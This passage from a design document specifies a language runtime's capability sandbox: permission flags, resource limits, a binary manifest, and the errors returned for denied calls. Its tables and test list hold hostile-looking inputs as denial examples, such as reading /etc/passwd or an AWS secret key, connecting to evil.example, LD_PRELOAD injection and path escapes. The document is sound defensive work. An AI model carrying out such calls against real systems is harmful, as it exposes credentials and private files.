forms, including `dir`), `exec`; the one SMC call under `read_smc_key` and `write_smc_key` (smc: the key is read back
from the record the call sends, so std's own code cannot ask for another).
Also checked: `open` (read; it opens for writing only where the write grant covers the path, otherwise the `File`
is read-only and `write_at` answers `PermissionDenied`), `sync_dir` (read), `start` and `start_with_input` (as
`run`), `udp_connect`, `udp_bind`, `send_to`, `connect_unix` and `listen_unix` (net, §4.5). `read_at`, `write_at`,
`size`, `truncate`, `sync` and the lock functions act on a `File` the program holds. Several of their runtime functions are also the runtime's own primitives
(`read_file_result` reads `/etc/hosts` for the resolver, `getenv_result` finds `PATH` for `run`, `path_exists` runs
inside `make_dir`), so each checked builtin gets its own wrapper that codegen calls, and the runtime keeps calling
the unchecked function. Without a policy a wrapper costs one load and branch.

### 4.9 Run limits

```
zontan run   [<policy>] [--max-memory=<size>] [--max-cpu-time=<seconds>] [--no-opt] <file> [args...]
zontan test  (the same flags) <file> [--json]
zontan build (the same flags) <file> [-o <out>] [--target ...]
```

- `<size>` is a whole number and a unit, `k`, `m` or `g` (KiB, MiB, GiB); a number without a unit is a usage error.
  The smallest value is `1m`; the value is rounded down to a multiple of 64 KB. `<seconds>` is a whole number from 1,
  with an optional `s`. Each flag may be given once. Both are usage errors with `--target wasm`, `--target web` and
  `--guard-heap`.
- A limit does not turn the policy on and a policy needs no limit. `build` embeds the limits in `zontan.manifest`; the
  binary always enforces them.
- `--max-memory` counts what the runtime hands to the program: heap pages, large blocks and the stacks of every task
  together, in 64 KB steps. Stacks are counted: an idle task is charged about 66 KB. Not counted: the binary image and
  its static data, kernel memory (socket buffers, page tables, threads), child programs.
- At the limit the heap that asked first trims what it holds free; then the task aborts with
  `out of memory: over --max-memory=256m`. In a task the abort ends that task and its heap and stack return to the
  budget; in `main` the program exits with 1.
- At `--max-cpu-time` the process writes `zontan: stopped: over --max-cpu-time=10` to stderr and exits with 1. All
  tasks share one budget; output still held in a stdout buffer is lost.
- Under `--allow-run` the limits bind the Zontan program only: a child gets no memory bound and inherits the CPU limit
  as its own budget. Bound a tree with a cgroup.

## 5. Visibility without source

`zontan effects <file>`:

```
$ zontan effects main.zt
main uses io, fs, net
tests use fs
$ zontan effects ./server
main uses io, fs, net
policy --allow-read=/srv/data --allow-net=127.0.0.1:8080
$ zontan effects ./expander
main uses desktop, keys
policy --allow-desktop --allow-keys
$ zontan effects ./charge
main uses io, smc
policy --allow-smc=bfD0,bfE0
```

- For a `.zt` file it checks the program (diagnostics as `check`, exit 1) and prints `main`'s `uses` and the union
  of the tests' `uses` (`none` when empty).
- For a binary it reads the `zontan.manifest` section and prints its `uses` and its policy (`policy none` without
  one), then `limits --max-memory=... --max-cpu-time=...` when the build set a limit (no line without one).
  `--json` prints `{"main": [...], "tests": [...], "policy": null or ["--allow-...", ...], "limits": null or
  ["--max-memory=...", "--max-cpu-time=..."]}`.
- `build` writes the manifest into every native binary: ELF section `zontan.manifest` (allocated, inside the loaded
  data segment), Mach-O section `__zt_manifest` in `__DATA` (followed by `__data`), wasm custom section
  `zontan.manifest` (`uses` only). The bytes are text, one item per line: `zontan-manifest 1`, then `uses io,fs,net`
  (a `--test` image: `tests-use ...`), then under a policy `sandbox` and one `allow-read ./data` line per grant
  (`allow-read *` for a bare flag). The runtime reads its policy from the same bytes, so the shown policy is the
  enforced one. A section, not a marker string, because a string literal in the program could otherwise imitate it.
  In `__TEXT` the bytes would be read-only, but the runtime writes the string's reference count.
- For a binary, `--json` prints `null` for the list the image does not have (`main` of a `--test` image, `tests` of
  a program); `policy --sandbox` is a policy with no grants. A file without the section (an older build, or not
  built by zontan) is reported on stderr, exit 1.
- `zontan check` output is unchanged (quiet on success, no extra tokens for agents).

## 6. Failure behaviour seen by agents

A denied call never aborts. It returns the error the function already has, and the runtime writes one line to
stderr, so a program that swallows the error (`read_file(p).unwrap_or("")`) still shows why it saw nothing. The
payload starts with the target as the program wrote it, then the reason, which names the flag:

| Call | Value | stderr line |
|---|---|---|
| `read_file("/etc/passwd")` with `--allow-read=./data` | `Err(PermissionDenied("/etc/passwd: outside --allow-read=./data"))` | `zontan: denied /etc/passwd: outside --allow-read=./data` |
| `write_file("out.txt", s)` with only `--allow-read=.` | `Err(PermissionDenied("out.txt: writing needs --allow-write=<path>"))` | `zontan: denied out.txt: writing needs --allow-write=<path>` |
| `exists("../secret")` with `--allow-read=.` | `false` | `zontan: denied ../secret: outside --allow-read=.` |
| `connect("evil.example", 443)` with `--allow-net=api.example.com` | `Err(NetOther("evil.example:443: not in --allow-net=api.example.com"))` | `zontan: denied evil.example:443: not in --allow-net=api.example.com` |
| `http_follow("http://api.example.com/x")` with `--allow-net=api.example.com`, redirected to `http://evil.example/` | `Err(NetOther("evil.example:80: not in --allow-net=api.example.com"))` | the same text after `zontan: denied ` |
| `listen("0.0.0.0", 8080)` with `--allow-net=127.0.0.1` | `Err(NetOther("0.0.0.0:8080: not in --allow-net=127.0.0.1"))` | the same text after `zontan: denied ` |
| `getenv("AWS_SECRET_ACCESS_KEY")` with `--allow-env=HOME` | `None` | `zontan: denied getenv("AWS_SECRET_ACCESS_KEY"): not in --allow-env=HOME` |
| `getenv("HOME")` with no `--allow-env` | `None` | `zontan: denied getenv("HOME"): needs --allow-env=HOME` |
| `run("curl", [...])` with `--allow-run=git` | `Err("curl: not in --allow-run=git")` | `zontan: denied curl: not in --allow-run=git` |
| `run(cmd)` with `env: ["LD_PRELOAD=x.so"]` | `Err("git: env[0] sets LD_PRELOAD, which --sandbox refuses")` | the same text after `zontan: denied ` |
| `run(cmd)` with `dir: "/etc"` and `--allow-read=.` | `Err("git: dir /etc: outside --allow-read=.")` | the same text after `zontan: denied ` |
| `run("git", [...])` with `--allow-run=git` where the kernel layer is unavailable | `Err("git: not started: no OS sandbox here to bind --allow-run programs (landlock_create_ruleset: ENOSYS)")` | the same text after `zontan: denied `, after one start line `zontan: --allow-run=git: will not start, no OS sandbox here (landlock_create_ruleset: ENOSYS)` ([sandbox](sandbox.md) §5) |
| `read_smc_key("bfE0")` with `--allow-smc=bfD0,bfF0` | `Err(NotGranted)` | `zontan: denied smc("bfE0"): not in --allow-smc=bfD0,bfF0` |
| `read_smc_key("bfD0")` under `--sandbox` with no `--allow-smc` (a test, which the gate lets through) | `Err(NotGranted)` | `zontan: denied smc("bfD0"): needs --allow-smc=bfD0` |
| `exec(image, args)` under a policy | abort, as every `exec` failure is today: `exec: refused under --sandbox` | the abort report |

The grant list in a message is the list as the runner wrote it. A grant that cannot be resolved at start (a missing
program in `--allow-run`) is reported once at start (`zontan: --allow-run=gti: not found in PATH`) and matches
nothing. `zontan run` validates grants before running and exits 2 on a malformed one (`--allow-net=a:b:c`) or on a
run grant the program could write (`--allow-run=./bin/tool: inside --allow-write=./bin, so the program could
replace it`).

## 7. Targets and measurement

| Target | Measured by |
|---|---|
| Every probe of §2 and every adversarial program fails cleanly (diagnostic, error value plus `zontan: denied`, or abort for `exec`), on linux-arm64, macos-arm64 and linux-x86-64 | `tests/capabilities/` in golden (expected stdout, stderr, exit), x86-64 through zt-x64-golden |
| Adversarial programs: forged handles, `<std>` spoof, `exec`, `..` and symlink escapes (in, out, absolute, chained), a missing write root created then escaped, a denied name never resolved (`x.invalid` must give the policy text, not "no such host"), `PATH` substitution, `LD_PRELOAD`, `getenv` of a secret, a granted child printing its environment, `Command.dir` outside the grants, `listen` on `0.0.0.0`, `exists` outside the root, a task inheriting the policy | the same suite |
| No policy: overhead within noise | copy, wordcount, word_freq, http, run_loop against the commit before stage 1 (zt-ab-batch) |
| Policy on: file opens at most 1.10x on a 20000-file read loop (019's shape), within noise on copy and wordcount; `connect`, `listen` and `run` within noise | a bench under `bench/perf` with and without `--allow-read` |
| No token regression | SPEC core grows by at most two lines (budget 11.5k tokens); details go to `zontan doc tooling`. If the core changes, rerun tasks 019-023, Small low, 8 runs: output tokens within the 8% noise of run 127 |
| Agents work under a narrow policy | new eval task 027: the prompt gives the exact run command (`--allow-read=./in --allow-write=./out --allow-net=127.0.0.1:<port>`); hidden tests run it under that policy. Pass and first-attempt rates equal Go, output tokens at most 1.6x Go (Go runs unconfined: it cannot enforce the policy) |
| The comparison row | goals.md: what Go cannot guarantee (§1 table), with task 027's numbers |

## 8. Stage plan

| Stage | Content | Model, effort |
|---|---|---|
| 0 | H1 (done, 4d72247), H2, H3 (literals, field assignment, `mut` field places and receivers), H4 (`File`, `Conn`, `Listener` in task results): one commit each with its fixture, full verify before each commit. Handoff 2026-11-21-zontan-cap-stage0-holes.md | large, high |
| 1 | Policy core: option parsing for `run`, `test`, `build` that takes the flags (and `--no-opt`) in any order before the file; validation; the policy text embedded in the image (data constant now, manifest section in stage 3); runtime parsing once; checked wrappers (§4.8) for `getenv`, `run` (§4.6 rules: no `PATH` search, `dir`, child environment, `LD_*`), `exec`, `connect`, `listen` and `http_*`; fs calls allowed or denied by kind (bare `--allow-read` / `--allow-write`; scoped paths are a usage error until stage 2); denial values and stderr lines (§6); E0302; inherited descriptors close-on-exec; wasm usage error; `zontan effects <file.zt>`; `tests/capabilities/` part 1. Handoff 2026-11-21-zontan-cap-stage1-policy.md | large, high |
| 2 | File scopes: the §4.3 walk (new `openat`/`fstat`-family intrinsics on linux-arm64, linux-x86-64 and macos-arm64; Go 1.24 `os.Root` port, pinned in `tools/upstream_sources.txt`), root identities, file and not-yet-existing grants, `Command.dir` and the run-grant-under-write-grant rule with scoped paths, `tests/capabilities/` part 2, the overhead bench; then SPEC §10 (one line), `zontan doc tooling` and the `cli` cookbook note | large, high |
| 3 | `zontan.manifest`: the bytes stay in a loaded segment and an ELF section header (Mach-O section) points at them, since the ELF writer's other extra sections are not loaded; wasm gets a custom section with `uses`; the runtime reads its policy there; `zontan effects <binary>` | large, high |
| 4 | Eval task 027, the 019-023 rerun if the core changed, the goals.md comparison row | mid, medium (harness runs: mid, low) |
| 5 | OS sandbox as defence in depth and to bind `--allow-run` children: Landlock file rules from the grants and TCP port rules where the kernel has them, a macOS sandbox profile, behaviour when unavailable. Done: [sandbox](sandbox.md), stages 5a-5d there | large, xhigh (design), then large, high |
